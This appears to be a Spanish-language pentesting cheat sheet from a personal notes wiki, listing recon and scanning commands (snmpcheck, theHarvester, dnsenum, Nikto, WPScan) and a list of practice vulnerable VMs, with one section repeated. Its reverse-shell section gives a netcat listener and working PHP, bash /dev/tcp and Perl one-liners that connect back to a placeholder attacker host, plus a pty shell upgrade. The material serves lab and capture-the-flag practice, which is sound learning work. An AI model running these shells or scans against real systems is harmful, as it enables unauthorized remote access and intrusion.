# [Crear wordlists de passwords](https://github.com/Mebus/cupp)

# [linux-exploit-sugester](https://github.com/mzet-/linux-exploit-suggester/blob/master/README.md)

# snmpcheck

Muestras la información obtenida por SNMP de forma amigable

`snmpcheck -t x.x.x.x`

# theharvester

Obtener información de un dominio desde diferentes motores de búsqueda:

`theharvester -d test.com -l 200 -b google`

# DNSenum

Mostrar toda la información posible de un dominio:

`dnsenum --enum test.com`

# Nikto


Vulnerabilidades web

` nikto  -C all -host x.x.x.x`

# Wordpress scaner

` wpscan –url http://IP/ –enumerate p`
# Reverse shell

Maquina atacante:

` nc -vlp 8080`

Maquina victima

	php -r '$sock=fsockopen("attackerip",8080);exec("/bin/sh -i <&3 >&3 2>&3");'`
	bash -i >& /dev/tcp/attackerip/8080 0>&1`
	perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"attackerip:443");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'

Una vez obtenida la shell:

	python -c 'import pty;pty.spawn("/bin/bash")'


# [ tips and tricks ](https://jivoi.github.io/2015/07/01/pentest-tips-and-tricks/)

# [[ NMAP ]]

# Pentesting

En este apartado se detallara el procedimiento aplicado para realizar el pentesting en cada VM:
## Level easy
* [[VM Lampiao - Drupal 32 bits]]
* [[VM Toppo - 32 bits]]
* [[Basic pentesting 1]]
* [[Basic pentesting 2]]
* [[Blacklight]]
# [ tips and tricks ](https://jivoi.github.io/2015/07/01/pentest-tips-and-tricks/)

# [[ NMAP ]]

# Pentesting

En este apartado se detallara el procedimiento aplicado para realizar el pentesting en cada VM:
## Level easy
* [[VM Lampiao - Drupal 32 bits]]
* [[VM Toppo - 32 bits]]
* [[Basic pentesting 1]]
* [[Basic pentesting 2]]
* [[Blacklight]]
* [[Derpstink]]